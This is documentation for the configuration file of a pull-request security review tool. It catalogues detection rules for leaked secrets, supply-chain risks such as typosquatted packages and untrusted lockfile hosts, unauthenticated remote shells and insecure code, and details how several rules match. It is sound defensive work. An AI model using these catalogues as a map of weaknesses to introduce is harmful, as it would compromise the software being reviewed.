# Configuration

Prism Review reads `.prism-review.yml` from the repository root by default. Every option is optional; missing values fall back to the defaults shown below.

## Rules by Area

Every rule is on by default. Each name links to what the rule reports, what it leaves out, and its options.

- **Secrets:** [`secret-in-diff`](#secrets), [`credential-file`](#credential-files), [`hardcoded-jwt-secret`](#hardcoded-jwt-secrets), [`hardcoded-session-secret`](#hardcoded-session-secrets), [`hardcoded-crypto-key`](#hardcoded-encryption-keys), [`public-env-secret`](#public-environment-variables), [`token-storage`](#token-storage), [`secret-logging`](#secret-logging), [`url-credentials`](#url-credentials), [`kubernetes-secret-values`](#kubernetes-secrets), [`deployment-env-secret`](#deployment-environment-secrets), [`iac-hardcoded-password`](#infrastructure-code-passwords), [`app-config-secret`](#application-config-passwords), [`ci-config-secret`](#ci-pipeline-secrets), [`configmap-secret`](#configmap-secrets), [`terraform-sensitive-value`](#terraform-sensitive-values), [`browser-secret-key`](#secret-keys-in-the-browser), [`long-lived-cloud-key`](#long-lived-cloud-keys), [`long-lived-service-account-token`](#long-lived-service-account-tokens), [`long-lived-signed-url`](#long-lived-signed-urls), [`default-credentials`](#default-passwords)
- **Supply Chain:** [`remote-script`](#remote-scripts), [`workflow-risk`](#workflow-risk), [`unpinned-action`](#unpinned-actions), [`subresource-integrity`](#subresource-integrity), [`insecure-package-source`](#insecure-package-sources), [`unpinned-deploy-image`](#unpinned-deployment-images), [`ci-script-injection`](#ci-script-injection), [`untrusted-model-code`](#model-files-that-run-code), [`workflow-credential-exposure`](#workflow-credential-exposure), [`mcp-server-config`](#mcp-server-configuration), [`agent-auto-approve`](#coding-agent-approvals), [`package-install-script`](#package-install-scripts), [`self-hosted-pr-runner`](#self-hosted-runners-for-pull-requests), [`workflow-artifact-poisoning`](#workflow-artifact-poisoning), [`privileged-pr-checkout`](#privileged-pull-request-checkout), [`unpinned-remote-source`](#unpinned-remote-sources), [`release-cache-poisoning`](#release-cache-poisoning), [`spoofable-bot-check`](#spoofable-bot-checks), [`workflow-all-secrets`](#workflows-exposing-every-secret), [`lockfile-source`](#lockfile-sources), [`lookalike-dependency`](#lookalike-dependencies), [`risky-dependency-version`](#risky-dependency-versions), [`stale-lockfile`](#stale-lockfiles), [`dependency-risk`](#dependency-risk), [`insecure-git-source`](#unencrypted-git-sources), [`open-package-registry`](#open-package-registries)
- **Infrastructure:** [`destructive-migration`](#destructive-migrations), [`privileged-container`](#privileged-containers), [`dockerfile-risk`](#dockerfile-risk), [`public-exposure`](#public-exposure), [`insecure-infrastructure`](#insecure-infrastructure), [`kubernetes-rbac`](#kubernetes-rbac), [`file-permissions`](#file-permissions), [`service-auth-disabled`](#service-authentication), [`directory-listing`](#directory-listing), [`database-tls-disabled`](#database-tls), [`host-path-mount`](#host-path-mounts), [`unauthenticated-function`](#unauthenticated-functions), [`ssh-server-config`](#ssh-server-settings), [`unconfined-container`](#container-sandboxes), [`mesh-mtls-disabled`](#service-mesh-mutual-tls), [`ops-tool-auth`](#operations-tools-without-login), [`public-cluster-api`](#public-kubernetes-apis), [`broker-plaintext-auth`](#broker-logins-without-tls), [`public-resource-policy`](#public-resource-policies), [`plain-http-endpoint`](#plain-http-endpoints), [`iam-privilege-escalation`](#iam-privilege-escalation), [`ci-oidc-trust`](#ci-oidc-trust), [`public-snapshot`](#public-images-and-snapshots), [`kubernetes-control-plane`](#kubernetes-control-plane), [`public-load-balancer`](#public-load-balancers), [`compose-published-port`](#compose-published-ports), [`ai-service-exposure`](#ai-service-exposure), [`ingress-snippet-annotations`](#ingress-snippet-annotations), [`nginx-config-risk`](#risky-nginx-configuration), [`open-proxy`](#open-forward-proxies), [`remote-shell-no-auth`](#remote-shells-without-a-login), [`allow-all-network-policy`](#allow-all-network-policies), [`cognito-guest-access`](#cognito-guest-access), [`gcp-default-service-account`](#default-google-cloud-service-accounts), [`mqtt-anonymous-access`](#anonymous-mqtt-brokers), [`remote-debugger-exposed`](#exposed-remote-debuggers), [`open-file-share`](#open-file-shares), [`privileged-pod-security`](#privileged-pod-security-namespaces), [`passwordless-sudo`](#passwordless-sudo-in-images), [`default-snmp-community`](#default-snmp-communities), [`database-api-no-auth`](#database-apis-without-a-login), [`eks-wildcard-trust`](#eks-roles-any-pod-can-assume), [`gcp-workload-identity-trust`](#open-workload-identity-pools)
- **Code:** [`disabled-security-check`](#disabled-security-checks), [`hidden-unicode`](#hidden-unicode), [`blanket-suppression`](#blanket-suppressions), [`risky-api`](#risky-apis), [`unescaped-html`](#unescaped-html), [`timing-unsafe-comparison`](#timing-unsafe-comparison), [`postmessage-origin`](#postmessage-origin), [`nosql-injection`](#nosql-injection), [`template-injection`](#template-injection), [`prototype-pollution`](#prototype-pollution), [`ldap-xpath-injection`](#ldap-and-xpath-injection), [`upload-filename`](#upload-file-names), [`reflected-xss`](#reflected-xss), [`log-injection`](#log-injection), [`static-iv`](#static-ivs), [`plaintext-password`](#plaintext-passwords), [`admin-route-auth`](#admin-route-access), [`zip-slip`](#archive-extraction), [`regex-injection`](#regular-expression-injection), [`electron-security`](#electron-security), [`unsafe-reflection`](#unsafe-reflection), [`command-injection`](#command-injection), [`weak-password-hashing`](#weak-password-hashing), [`jwt-without-expiry`](#jwt-expiry), [`weak-tls`](#weak-tls), [`security-headers`](#security-headers), [`debug-endpoint`](#debug-endpoints), [`mobile-security`](#mobile-app-settings), [`insecure-temp-file`](#temporary-files), [`host-header`](#host-header), [`unsafe-html-config`](#html-sanitizer-settings), [`websocket-origin`](#websocket-origins), [`weak-password-policy`](#password-policies), [`request-size-limit`](#request-size-limits), [`long-session`](#session-lifetimes), [`open-access`](#open-access), [`brute-force-protection`](#brute-force-protection), [`ssh-host-key`](#ssh-host-keys), [`grpc-plaintext`](#grpc-without-tls), [`error-details`](#error-details), [`weak-key-size`](#weak-key-sizes), [`spoofable-client-ip`](#client-ip-spoofing), [`plaintext-credentials`](#plaintext-credentials), [`weak-oauth-flow`](#oauth-and-openid-connect), [`static-root-exposure`](#static-root-exposure), [`dev-console-exposed`](#developer-consoles), [`saml-validation-disabled`](#saml-validation), [`polymorphic-deserialization`](#polymorphic-deserialization), [`session-id-in-url`](#session-ids-in-urls), [`llm-code-execution`](#llm-code-execution), [`android-exported-component`](#exported-android-components), [`mobile-data-protection`](#mobile-data-protection), [`jwt-signature-bypass`](#jwt-signature-bypass), [`sql-injection`](#sql-injection), [`insecure-web-config`](#insecure-web-configuration), [`weak-crypto`](#weak-cryptography), [`untrusted-input`](#untrusted-input), [`xml-external-entities`](#xml-external-entities), [`mass-assignment`](#mass-assignment), [`redos`](#regular-expression-denial-of-service), [`production-source-map`](#production-source-maps), [`webview-js-bridge`](#webview-javascript-bridges), [`webview-file-access`](#webview-file-access), [`assert-access-check`](#access-checks-written-as-asserts), [`mutable-pending-intent`](#mutable-pendingintents), [`supabase-missing-rls`](#supabase-tables-without-row-level-security)
- **Tests:** [`missing-tests`](#missing-tests), [`skipped-tests`](#skipped-tests)
- **Review Scope:** [`incomplete-review`](#rules-without-options), [`large-diff`](#large-diff), [`sensitive-files`](#sensitive-files), [`config-change`](#rules-without-options), [`review-control-change`](#review-control-changes), [`oversized-patch`](#rules-without-options)

## Where the Configuration Comes From

The action reads the configuration from the **base commit** of the pull request through the GitHub contents API, not from the pull request itself. A pull request that edits the configuration is reviewed with the rules that were already merged, and the edit is reported by the `config-change` rule.

- `config-path` selects the file. It must be a relative path inside the repository; absolute paths and `..` segments fail the run.
- When the file does not exist on the base commit, the defaults apply and the log says so. This is the case for the pull request that first adds a configuration file, which also receives a high-risk `config-change` finding.
- The CLI reads the file from disk, because it reviews local diffs and has no base commit. It uses `.prism-review.yml` in the current directory when present, or the file passed with `--config`; a `--config` path that does not exist is an error rather than a silent fallback to the defaults.

### `extends`

A configuration can extend another file, so several repositories share one set of rules and each keeps only what it changes:

```yaml
# .prism-review.yml
extends: acme/policies/prism-review.yml@v2
check:
  failOn: high
```

- `extends: owner/repo/path@ref` reads a file from another repository at a tag, branch, or commit. Pin a tag or a commit SHA: a branch can change the rules of every repository that extends it without a pull request to any of them.
- `extends: path/in/this/repo.yml` reads a file from the same repository. The action reads it from the base commit, like the configuration itself, and `config-change` reports a pull request that changes it.
- The extended file can extend another one, up to five files deep. A file that extends one that extends it back is an error.
- Settings are laid over the extended ones: mappings, such as `rules` or `severity`, merge key by key, and lists, such as `ignorePaths` or `testGlobs`, and single values replace the extended ones. The merged result is checked like a single file, and an error names the file it came from.
- The action reads other repositories with its `github-token`. The default `GITHUB_TOKEN` can read public repositories and the current one; for a private repository, pass a token that can read it, such as a GitHub App installation token with read access to the shared repository.
- The CLI reads files in the repository from the current directory, as its root, and other repositories through the GitHub API, using `GITHUB_TOKEN` or `GH_TOKEN` when one is set, and `GITHUB_API_URL` for GitHub Enterprise Server.
- An extended file that cannot be found or read fails the run, rather than falling back to the defaults, so a moved or private shared file does not turn the checks off unnoticed.

## Example

```yaml
risk:
  largeDiff:
    maxFiles: 25
    maxChangedLines: 800

rules:
  missingTests:
    enabled: true
    sourceGlobs:
      - "src/**/*.{ts,tsx,js,jsx}"
    testGlobs:
      - "**/*.test.*"
      - "**/*.spec.*"
      - "**/__tests__/**"
      - "**/test/**"
      - "**/tests/**"
      - "**/spec/**"
      - "**/test_*.py"
      - "**/*_test.py"
      - "**/tests.py"
      - "**/*_test.go"
      - "**/*_spec.rb"
      - "**/*_test.rb"
      - "**/src/test/**"
      - "**/*Test.php"
      - "**/*Tests.cs"
      - "**/*Test.cs"
      - "**/*.Tests/**"
      - "**/*Tests.swift"
  sensitiveFiles:
    enabled: true
    patterns:
      - ".github/workflows/**"
      - "**/auth/**"
      - "**/permissions/**"
      - "**/migrations/**"
  dependencyRisk:
    enabled: true
    manifests:
      - "package.json"
      - "package-lock.json"
      - "pnpm-lock.yaml"
      - "yarn.lock"
      - "requirements.txt"
      - "pyproject.toml"
      - "poetry.lock"
      - "go.mod"
      - "go.sum"
      - "Cargo.toml"
      - "Cargo.lock"
  secretInDiff:
    enabled: true
  skippedTests:
    enabled: true
  blanketSuppression:
    enabled: true
  riskyApis:
    enabled: true
  unescapedHtml:
    enabled: true
  timingUnsafeComparison:
    enabled: true
  postMessageOrigin:
    enabled: true
  nosqlInjection:
    enabled: true
  templateInjection:
    enabled: true
  prototypePollution:
    enabled: true
  ldapXpathInjection:
    enabled: true
  uploadFilename:
    enabled: true
  reflectedXss:
    enabled: true
  logInjection:
    enabled: true
  staticIv:
    enabled: true
  plaintextPassword:
    enabled: true
  adminRouteAuth:
    enabled: true
  zipSlip:
    enabled: true
  regexInjection:
    enabled: true
  electronSecurity:
    enabled: true
  unsafeReflection:
    enabled: true
  commandInjection:
    enabled: true
  weakPasswordHashing:
    enabled: true
  remoteScripts:
    enabled: true
  disabledSecurityChecks:
    enabled: true
  sqlInjection:
    enabled: true
  insecureWebConfig:
    enabled: true
  weakCrypto:
    enabled: true
  untrustedInput:
    enabled: true
  xmlExternalEntities:
    enabled: true
  massAssignment:
    enabled: true
  redos:
    enabled: true
  workflowRisk:
    enabled: true
  unpinnedActions:
    enabled: true
    allowedOwners:
      - "actions"
      - "github"
  subresourceIntegrity:
    enabled: true
  insecurePackageSource:
    enabled: true
  destructiveMigration:
    enabled: true
  dockerfileRisk:
    enabled: true
  privilegedContainers:
    enabled: true
  publicExposure:
    enabled: true
  insecureInfrastructure:
    enabled: true
  kubernetesRbac:
    enabled: true
  filePermissions:
    enabled: true
  credentialFiles:
    enabled: true
  hardcodedJwtSecret:
    enabled: true
  hardcodedSessionSecret:
    enabled: true
  hardcodedCryptoKey:
    enabled: true
  jwtWithoutExpiry:
    enabled: true
  weakTls:
    enabled: true
  securityHeaders:
    enabled: true
  debugEndpoint:
    enabled: true
  mobileSecurity:
    enabled: true
  insecureTempFile:
    enabled: true
  publicEnvSecret:
    enabled: true
  hostHeader:
    enabled: true
  unsafeHtmlConfig:
    enabled: true
  websocketOrigin:
    enabled: true
  weakPasswordPolicy:
    enabled: true
  requestSizeLimit:
    enabled: true
  tokenStorage:
    enabled: true
  longSession:
    enabled: true
  openAccess:
    enabled: true
  bruteForceProtection:
    enabled: true
  sshHostKey:
    enabled: true
  grpcPlaintext:
    enabled: true
  errorDetails:
    enabled: true
  weakKeySize:
    enabled: true
  spoofableClientIp:
    enabled: true
  plaintextCredentials:
    enabled: true
  weakOauthFlow:
    enabled: true
  staticRootExposure:
    enabled: true
  serviceAuthDisabled:
    enabled: true
  directoryListing:
    enabled: true
  databaseTlsDisabled:
    enabled: true
  hostPathMount:
    enabled: true
  unauthenticatedFunction:
    enabled: true
  devConsoleExposed:
    enabled: true
  sshServerConfig:
    enabled: true
  unconfinedContainer:
    enabled: true
  meshMtlsDisabled:
    enabled: true
  opsToolAuth:
    enabled: true
  publicClusterApi:
    enabled: true
  brokerPlaintextAuth:
    enabled: true
  publicResourcePolicy:
    enabled: true
  plainHttpEndpoint:
    enabled: true
  unpinnedDeployImage:
    enabled: true
  samlValidationDisabled:
    enabled: true
  polymorphicDeserialization:
    enabled: true
  ciScriptInjection:
    enabled: true
  iamPrivilegeEscalation:
    enabled: true
  sessionIdInUrl:
    enabled: true
  llmCodeExecution:
    enabled: true
  untrustedModelCode:
    enabled: true
  kubernetesSecretValues:
    enabled: true
  deploymentEnvSecret:
    enabled: true
  iacHardcodedPassword:
    enabled: true
  appConfigSecret:
    enabled: true
  ciConfigSecret:
    enabled: true
  workflowCredentialExposure:
    enabled: true
  androidExportedComponent:
    enabled: true
  mobileDataProtection:
    enabled: true
  mcpServerConfig:
    enabled: true
  agentAutoApprove:
    enabled: true
  packageInstallScript:
    enabled: true
  ciOidcTrust:
    enabled: true
  configMapSecret:
    enabled: true
  publicSnapshot:
    enabled: true
  kubernetesControlPlane:
    enabled: true
  publicLoadBalancer:
    enabled: true
  composePublishedPort:
    enabled: true
  jwtSignatureBypass:
    enabled: true
  selfHostedPrRunner:
    enabled: true
  workflowArtifactPoisoning:
    enabled: true
  privilegedPrCheckout:
    enabled: true
  aiServiceExposure:
    enabled: true
  unpinnedRemoteSource:
    enabled: true
  terraformSensitiveValue:
    enabled: true
  releaseCachePoisoning:
    enabled: true
  productionSourceMap:
    enabled: true
  browserSecretKey:
    enabled: true
  ingressSnippetAnnotations:
    enabled: true
  spoofableBotCheck:
    enabled: true
  workflowAllSecrets:
    enabled: true
  nginxConfigRisk:
    enabled: true
  openProxy:
    enabled: true
  webviewJsBridge:
    enabled: true
  remoteShellNoAuth:
    enabled: true
  longLivedCloudKey:
    enabled: true
  allowAllNetworkPolicy:
    enabled: true
  cognitoGuestAccess:
    enabled: true
  gcpDefaultServiceAccount:
    enabled: true
  longLivedServiceAccountToken:
    enabled: true
  mqttAnonymousAccess:
    enabled: true
  remoteDebuggerExposed:
    enabled: true
  openFileShare:
    enabled: true
  privilegedPodSecurity:
    enabled: true
  passwordlessSudo:
    enabled: true
  defaultSnmpCommunity:
    enabled: true
  assertAccessCheck:
    enabled: true
  insecureGitSource:
    enabled: true
  longLivedSignedUrl:
    enabled: true
  mutablePendingIntent:
    enabled: true
  supabaseMissingRls:
    enabled: true
  defaultCredentials:
    enabled: true
  databaseApiNoAuth:
    enabled: true
  openPackageRegistry:
    enabled: true
  eksWildcardTrust:
    enabled: true
  gcpWorkloadIdentityTrust:
    enabled: true
  webviewFileAccess:
    enabled: true
  secretLogging:
    enabled: true
  urlCredentials:
    enabled: true
  lockfileSources:
    enabled: true
    allowedSources: []

security:
  maxPatchBytes: 200000
  redaction:
    allowlist: []

comment:
  mode: "upsert"
  includeLowSeverity: false
  checklist: []
  codeOwners: true
  dependencyChanges: true

annotations:
  enabled: false
  includeLowSeverity: false

check:
  failOn: "never"

ai:
  enabled: false

ignorePaths: []
ignoreGenerated: true

severity: {}
```

Invalid values fail the run with the file and the field that was rejected, for example `Invalid Prism Review configuration in .prism-review.yml at 1a2b3c4: risk.largeDiff.maxFiles: Too small: expected number to be >0`.

## Large Diff

### `risk.largeDiff.maxFiles` and `risk.largeDiff.maxChangedLines`

The `large-diff` rule reports a warning when a pull request changes more than `maxFiles` files, 25 by default, or more than `maxChangedLines` added and deleted lines, 800 by default. Files matched by `ignorePaths` are not counted. The same thresholds raise the risk level to medium. `severity: { large-diff: off }` turns the rule and that size check off.

## Missing Tests

### `rules.missingTests.sourceGlobs` and `rules.missingTests.testGlobs`

The `missing-tests` rule reports a warning when a file matched by `sourceGlobs` changed and no file matched by `testGlobs` did. `sourceGlobs` defaults to `src/**/*.{ts,tsx,js,jsx}`; add globs for the other source directories and languages of your repository, such as `app/**/*.py`. The default `testGlobs` cover the usual test file names of the languages Prism Review reads, and the `test/`, `tests/`, and `spec/` directories, shown in the example above. Other rules use `testGlobs` too, to skip test files. Files matched by `ignorePaths` are not counted.

### `rules.missingTests.enabled`

`false` turns the rule off.

## Sensitive Files

### `rules.sensitiveFiles.patterns`

The `sensitive-files` rule reports a high-risk finding for each changed file that matches one of these globs, and a warning for each other file whose path contains a built-in sensitive word: `auth`, `permission`, `role`, `session`, `token`, `jwt`, `billing`, `payment`, `secret`, `migration`, `workflow`, or `Dockerfile`. A glob is a choice the repository made, so it applies to every file; a word in a path is a weaker signal, so it is only a warning, and documentation (`.md`, `.rst`, `.txt`, and similar), test files matched by `rules.missingTests.testGlobs`, and fixture directories are not reported for it. To make a word match high, add a glob for it, such as `**/billing/**`.

The path is split into words on `/`, `.`, `-`, `_`, and camelCase, and a word counts when it contains a sensitive word, so `src/errors/Unauthorized.ts`, `pkg/jwtauth/`, `src/accesstoken.ts`, and `db/migrations/` are reported. A short list of words that only look related is left out: `author` and its forms (but not `authorize`), `tokenize`, `parole`, and `secretary`. That keeps `docs/rule-authoring.md`, `AUTHORS`, and `src/tokenizer.ts` from being reported.

A glob without a `/`, such as `*.tf`, matches the file name in any directory, as in `.gitignore`. A glob with a `/` matches the whole path from the repository root.

### `rules.sensitiveFiles.enabled`

Set to `false` to turn the rule off, including the built-in words.

## Dependency Risk

### `rules.dependencyRisk.manifests`

The `dependency-risk` rule warns for each changed file that matches one of these globs, so dependency changes get a supply-chain review; `lockfile-source` checks where the packages in lockfiles come from. A glob without a `/`, such as the default `package.json`, matches the file name in any directory, so manifests in monorepo packages are covered. The defaults cover Node.js, Python, Go, and Rust manifests and lockfiles, and the message names the ecosystem. `rules.dependencyRisk.enabled: false` turns the rule off.

## Lockfile Sources

### `rules.lockfileSources.allowedSources`

The `lockfile-source` rule reads the download URLs that added lines put in lockfiles and registry settings. A lockfile can point a familiar package name at any tarball, and few reviewers read lockfile diffs, so a changed URL is easy to miss.

| Reported | Severity |
| --- | --- |
| A URL on a host that is not an allowed registry | High, with the host named |
| A URL over plain `http://` | High |
| A Git dependency: `git+https://`, `git+ssh://`, a GitHub, GitLab, or Bitbucket tarball, or a `GIT` section in `Gemfile.lock` | Warning |
| A pip `--trusted-host`, which turns off TLS verification for that host | High |
| A go.mod `replace` that points a module at a different module, such as `golang.org/x/crypto => github.com/someone/crypto` | Warning, with the module named |
| A pip `--extra-index-url`, which lets a public package with the same name as a private one win | Warning |

It reads `resolved` and `resolution` in `package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock` (v1 and berry), and `pnpm-lock.yaml`; `url` in `poetry.lock`, `Pipfile`, and `Pipfile.lock`; `registry`, `url`, and `git` in `uv.lock`; `replace` directives in `go.mod`; `source` in `Cargo.lock`; `remote` in `Gemfile.lock`; index options, `--trusted-host`, and direct URLs in `requirements*.txt` and `requirements/*.in`; `registry` in `.npmrc`; `npmRegistryServer` in `.yarnrc.yml`; and `index-url` and `trusted-host` in `pip.conf`. npm lockfile v1 keeps Git and tarball URLs in `version`, which is read too. In `pyproject.toml`, it reads `name @ URL` dependencies, `index-url` and `extra-index-url`, `url` in `[[tool.poetry.source]]`, `[[tool.uv.index]]`, and `[[tool.pdm.source]]`, and inline `{ git = ... }` and `{ url = ... }` tables such as uv sources and Poetry dependencies. Other tables' `url` keys, such as `[project.urls]`, are not package sources.

The public registries are always allowed: `https://registry.npmjs.org/`, `https://registry.yarnpkg.com/`, `https://pypi.org/`, `https://files.pythonhosted.org/`, `https://rubygems.org/`, `https://index.crates.io/`, `https://static.crates.io/`, and `https://github.com/rust-lang/crates.io-index`. Add private registries as URL prefixes:

```yaml
rules:
  lockfileSources:
    allowedSources:
      - "https://npm.pkg.github.com/"
      - "https://artifactory.acme.example/api/npm/"
      - "https://download.pytorch.org/whl/"
```

A URL is allowed when its scheme and host match and its path continues the prefix at a `/`, so `https://artifactory.acme.example/api/npm-evil/` does not match the second entry. Entries must be http or https URLs.

Local packages (`file:`, workspaces, a go.mod `replace` with a local path or the same module path), registry versions without a URL, and comments are not reported, and neither are lockfiles under test or fixture directories. Like `secret-in-diff`, the rule reads patches before the size limit and redaction, since lockfile diffs are often large and URLs can carry credentials; only the host, or the module path of a go.mod `replace`, is shown. It also checks lockfiles matched by `ignorePaths`. `rules.lockfileSources.enabled: false` turns it off.

## Lookalike Dependencies

The `lookalike-dependency` rule reads the dependencies added in manifests and reports a warning when a name is one character away from a widely used package in the same registry: one character added, removed, or replaced, or two neighbors swapped, such as `expresss`, `lodahs`, or `reqeusts`. A digit replaced by another, as in `rxjava2` and `rxjava3`, is usually another major version in the name, and is not reported. Typosquatters publish such names to catch a mistyped install. The names are compared with a list bundled with Prism Review, so no network call is made.

| Registry | Files | Read from |
| --- | --- | --- |
| npm | `package.json` | `"name": "version"` entries whose value looks like a version, tag, or source, outside `version` and `engines`, including scoped names such as `@types/node` |
| PyPI | `requirements*.txt`, `requirements/*.in` | each requirement line |
| PyPI | `pyproject.toml` | quoted requirements with a version specifier, such as `"requests>=2.31"`, and Poetry dependency tables |
| PyPI | `Pipfile` | `[packages]` and `[dev-packages]` |
| RubyGems | `Gemfile`, `*.gemspec` | `gem "name"` and `add_dependency "name"` |
| crates.io | `Cargo.toml` | dependency tables, including `[dev-dependencies]` and `[workspace.dependencies]` |
| Go | `go.mod` | `require` lines and `require ( ... )` blocks, not `replace` or `exclude` |
| Packagist | `composer.json` | `"vendor/name": "version"` entries; platform requirements such as `php` and `ext-json` are not packages |
| NuGet | `*.csproj`, `*.fsproj`, `*.vbproj`, `Directory.Packages.props`, `Directory.Build.props` | `<PackageReference>`, `<PackageVersion>`, and `<GlobalPackageReference>` on one line; a version given as a child element reads as none |
| NuGet | `packages.config` | `<package id="..." version="..." />` |
| Maven | `pom.xml` | `<dependency>` blocks, read across lines; a dependency changed by any line of its block, such as its `<version>`, counts as changed |
| Maven | `build.gradle`, `build.gradle.kts` | `"group:artifact:version"` strings after a configuration such as `implementation`, `api`, `testImplementation`, `kapt`, or `classpath`, also inside `platform(...)`, and `group:`, `name:`, `version:` maps |
| Maven | `libs.versions.toml` | `[libraries]` entries given as `"group:artifact:version"`, or with `module` or `group` and `name`; a `version.ref` reads as no version |

Names of 3 characters or less, scoped npm packages such as `@acme/utils`, and names exactly like a popular package are not reported. Scoped packages are still read for the Dependency Changes table and the other dependency rules. PyPI names are compared the way PyPI does, ignoring case and treating `-`, `_`, and `.` alike. Go module paths are compared without their major version suffix, so `github.com/go-chi/chi/v5` and `gopkg.in/yaml.v3` are the same projects as without `/v5` and `.v3`. Maven dependencies are named `group:artifact`, such as `com.google.guava:guava`. Only added lines are read, and a TOML table must be visible in the diff for its entries to be read. Test data and fixture directories are skipped. The rule complements `dependency-risk`, which reports every manifest change, and `lockfile-source`, which checks where packages are downloaded from.

### `rules.lookalikeDependencies.allowed`

Dependency names that are the intended packages, though they look like popular ones, compared without case. A name listed here is never reported.

### `rules.lookalikeDependencies.enabled`

`false` turns the rule off.

## Risky Dependency Versions

The `risky-dependency-version` rule reads the same dependency changes as the Dependency Changes table and reports a warning for two kinds of change:

- **An older version.** The first version number in the requirement goes down, such as `lodash` from `4.17.21` to `4.17.20`, or `requests` from `>=2.31` to `>=2.0`. Only the parts both versions give are compared, so Cargo's `1` after `1.0.193` is not older. Versions that are URLs, Git or local sources, or npm aliases are not compared.
- **A version left open.** A bounded requirement becomes one with no upper bound: no version, `*`, `x`, `latest`, `next`, or only lower bounds such as `>=2.0`. A caret or tilde range, such as `^4.17.21`, Cargo's `1.2`, or RubyGems' `~> 7.1`, is bounded and not reported. A new npm or Cargo dependency added as `*` or `latest` is reported too; new PyPI and RubyGems dependencies without a version are not, since those manifests often leave versions to a lockfile. pip-compile inputs, `requirements*.in`, are skipped for open versions, because they are loose on purpose. For Maven and Gradle, `+`, `latest.release`, `LATEST`, `RELEASE`, and ranges with no upper bound, such as `[1.0,)`, are open, and reported for new dependencies too; a dependency with no version is not, since a BOM or parent POM manages it, and the Dependency Changes table shows its version as `managed`.

### `rules.riskyDependencyVersions.enabled`

`false` turns the rule off.

## Stale Lockfiles

The `stale-lockfile` rule reports a warning when a manifest's dependencies change, as in the Dependency Changes table, but the lockfile that pins them is not part of the pull request. The next install then resolves versions nobody reviewed, or fails in CI with a frozen lockfile.

| Manifest | Lockfiles |
| --- | --- |
| `package.json` | `package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock`, `pnpm-lock.yaml`, `bun.lock`, `bun.lockb` |
| `pyproject.toml` | `poetry.lock`, `uv.lock`, `pdm.lock` |
| `Pipfile` | `Pipfile.lock` |
| `Gemfile` | `Gemfile.lock` |
| `Cargo.toml` | `Cargo.lock` |
| `go.mod` | `go.sum` |
| `composer.json` | `composer.lock` |
| `*.csproj`, `*.fsproj`, `*.vbproj` | `packages.lock.json`, in the project's own directory only, since each project has its own |
| `build.gradle`, `build.gradle.kts` | `gradle.lockfile`, in the project's own directory only |

- The rule only reports a manifest whose repository uses a lockfile: one of its lockfiles must exist on the base commit, in the manifest's directory or a directory above it, as at the root of a workspace. The nearest one counts. The action lists those directories through the contents API, at most 20 per run and only when a manifest's dependencies change; the CLI looks in the working tree.
- Any change to one of the lockfiles in that directory, including adding a new one, counts as an update. Removing a manifest is not reported.
- `requirements*.txt` pins versions itself and `*.gemspec` describes a library, so neither is checked.
- When the directories cannot be listed, the run logs a warning and the rule reports nothing.

### `rules.staleLockfiles.enabled`

`false` turns the rule off, and the action makes no calls for it.

## Skipped Tests

### `rules.skippedTests.enabled`

The `skipped-tests` rule reports a warning, with the first line number, when a pull request adds a focus or skip marker to a test file. A focused test makes the runner skip every other test in scope, and a skipped test stops running without failing anything.

| Framework | Focused | Skipped |
| --- | --- | --- |
| Jest, Vitest, Mocha, Jasmine, `node:test` | `describe.only`, `it.only`, `test.only` (and `.each`), `fdescribe`, `fit` | `describe.skip`, `it.skip`, `test.skip` (and `.each`), `xdescribe`, `xit`, `xtest` |
| pytest, unittest | | `@pytest.mark.skip`, `@pytest.mark.skipif`, `pytest.skip(...)`, `@unittest.skip`, `@unittest.skipIf`, `@unittest.skipUnless` |
| Go | | `.Skip`, `.Skipf`, `.SkipNow` on any receiver, such as `t`, `b`, or `s.T()` |
| Rust | | `#[ignore]` |
| RSpec, Minitest | `fit`, `fdescribe`, `fcontext` and the other `f`-prefixed blocks, `focus: true`, `:focus` | `xit`, `xdescribe`, `xcontext` and the other `x`-prefixed blocks, `skip`, `pending` |
| JUnit, TestNG | | `@Disabled`, `@Ignore`, `@Test(enabled = false)` |
| PHPUnit, Pest | `->only()` | `$this->markTestSkipped(...)`, `$this->markTestIncomplete(...)`, and `->skip(...)` chained on a Pest test, but not Laravel's `->skip(10)` |
| xUnit, NUnit, MSTest | | `[Fact(Skip = ...)]`, `[Theory(Skip = ...)]`, `[Ignore]`, including combined forms such as `[Test, Ignore("...")]` |
| XCTest, Swift Testing | | `throw XCTSkip(...)`, `XCTSkipIf`, `XCTSkipUnless`, `@Test(.disabled(...))` |

Only files matched by `rules.missingTests.testGlobs` are checked, so the same calls in application code are not reported, and each framework's markers only count in files of its own language. JavaScript markers must not follow a `.`, so calls such as `chart.fit(...)` do not count, and RSpec markers must start the line and not be an assignment. The exception is Rust's `#[ignore]`, which is checked in every `.rs` file because unit tests live next to the code and the attribute only applies to tests.

Conditional skips such as `skipif` are reported too: the reviewer should know where a test stops running, even when it is intended. Removing a marker is never reported.

Adding a skip marker counts as a test change, so it also keeps `missing-tests` quiet; this rule is what reports it.

## Blanket Suppressions

### `rules.blanketSuppression.enabled`

The `blanket-suppression` rule warns, with the first line number, when a pull request adds a lint or type check suppression that does not name the checks it turns off. Such a suppression hides every problem in its scope, including ones introduced later.

| Tool | Reported | Not reported |
| --- | --- | --- |
| ESLint | `/* eslint-disable */`, `// eslint-disable-next-line`, `// eslint-disable-line` with no rule names | the same comments followed by rule names |
| TypeScript | `// @ts-nocheck`, `// @ts-ignore` | `// @ts-expect-error` |
| flake8, Ruff | `# noqa`, `# flake8: noqa`, `# ruff: noqa` | `# noqa: E501` |
| mypy, Pyright | `# type: ignore`, `# mypy: ignore-errors` | `# type: ignore[arg-type]` |
| Pylint | `# pylint: disable=all` | `# pylint: disable=line-too-long` |
| golangci-lint | `//nolint` | `//nolint:errcheck` |
| Rust | `#[allow(warnings)]`, `#[allow(clippy::all)]`, and the `#![...]` forms | `#[allow(dead_code)]` |
| RuboCop | `# rubocop:disable all`, `# rubocop:todo all` | `# rubocop:disable Metrics/MethodLength` |
| Java, Kotlin | `@SuppressWarnings("all")`, `// CHECKSTYLE:OFF`, `// NOSONAR` | `@SuppressWarnings("unchecked")` |
| C# | `#pragma warning disable` with no codes, `// ReSharper disable All` | `#pragma warning disable CS0618` |
| SwiftLint | `// swiftlint:disable all`, including the `:next`, `:this`, and `:previous` forms | `// swiftlint:disable force_cast` |
